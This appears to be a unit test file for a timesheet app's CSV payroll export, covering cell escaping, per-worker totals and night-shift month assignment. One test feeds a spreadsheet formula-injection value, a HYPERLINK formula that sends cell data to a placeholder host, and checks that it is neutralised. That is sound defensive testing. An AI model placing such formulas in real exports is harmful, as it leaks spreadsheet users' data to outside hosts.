// Unit tests for the CSV export. Run with `npm test`.

import { test } from 'node:test';
import assert from 'node:assert/strict';

import { csvCell, payrollRows, punchMonths } from '../js/export.js';
import { buildShifts, monthSummary } from '../js/timesheet.js';
import { zonedDate } from '../js/format.js';

test('a cell that Excel would run as a formula is neutralised', () => {
  assert.equal(csvCell('=HYPERLINK("https://x/?"&A1)'), `"'=HYPERLINK(""https://x/?""&A1)"`);
  assert.equal(csvCell('+1+2'), "'+1+2");
  assert.equal(csvCell('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(csvCell('-x'), "'-x");
});

test('numbers, durations and plain text are left alone', () => {
  assert.equal(csvCell('-1:30'), '-1:30');
  assert.equal(csvCell('7,5'), '7,5');
  assert.equal(csvCell('Entró antes'), 'Entró antes');
  assert.equal(csvCell(null), '');
  assert.equal(csvCell('a;b'), '"a;b"');
});

test('payroll file: one row per person with totals, absences and open corrections', () => {
  const local = (d, h) => zonedDate(2026, 11, d, h).toISOString();
  const luis = { id: 'luis', name: 'Luis', role: 'worker', schedule: 'full', weeklyHours: 40 };
  const marta = { id: 'marta', name: 'Marta', role: 'worker', schedule: 'part', weeklyHours: 20 };
  const { shifts } = buildShifts([
    { id: 'p1', workerId: 'luis', type: 'clock_in', at: local(9, 9), status: 'original' },
    { id: 'p2', workerId: 'luis', type: 'clock_out', at: local(9, 19), status: 'original' },
  ], zonedDate(2026, 11, 30));
  const absences = [{ id: 'a1', workerId: 'marta', kind: 'sick_leave', fromDate: '2026-11-03', toDate: '2026-11-04', cancels: null }];
  const { header, rows } = payrollRows([
    { worker: luis, summary: monthSummary(luis, shifts, '2026-11', absences), openCorrections: 1 },
    { worker: marta, summary: monthSummary(marta, [], '2026-11', absences), openCorrections: 0 },
  ]);
  assert.equal(rows.length, 2);
  assert.equal(header.length, rows[0].length);
  const col = (name) => header.indexOf(name);
  assert.equal(rows[0][col('trabajador')], 'Luis');
  assert.equal(rows[0][col('dias_trabajados')], 1);
  assert.equal(rows[0][col('horas_trabajadas')], '10:00');
  assert.equal(rows[0][col('correcciones_abiertas')], 1);
  assert.equal(rows[1][col('dias_baja')], 2);
  assert.equal(rows[1][col('horas_trabajadas')], '0:00');
});

test('a night shift counts in the month it started, in the CSV as in the summary', () => {
  const punches = [
    { id: 'in', workerId: 'luis', type: 'clock_in', at: zonedDate(2026, 10, 31, 22).toISOString() },
    { id: 'out', workerId: 'luis', type: 'clock_out', at: zonedDate(2026, 11, 1, 2).toISOString() },
    { id: 'gone', workerId: 'luis', type: 'clock_in', at: zonedDate(2026, 11, 2, 9).toISOString() },
  ];
  const corrections = [
    { id: 'v', kind: 'void', status: 'applied', targetPunchId: 'gone', workerId: 'luis' },
    { id: 'a', kind: 'add', status: 'applied', workerId: 'luis', punchType: 'clock_in', at: zonedDate(2026, 11, 30, 23).toISOString() },
  ];
  const months = punchMonths(punches, corrections, zonedDate(2026, 12, 2, 12));
  assert.equal(months.get('in'), '2026-10');
  assert.equal(months.get('out'), '2026-10', 'the clock-out after midnight stays with its shift');
  assert.equal(months.get('gone'), '2026-11', 'a voided punch keeps its own month');
  assert.equal(months.get('c-a'), '2026-11');
});
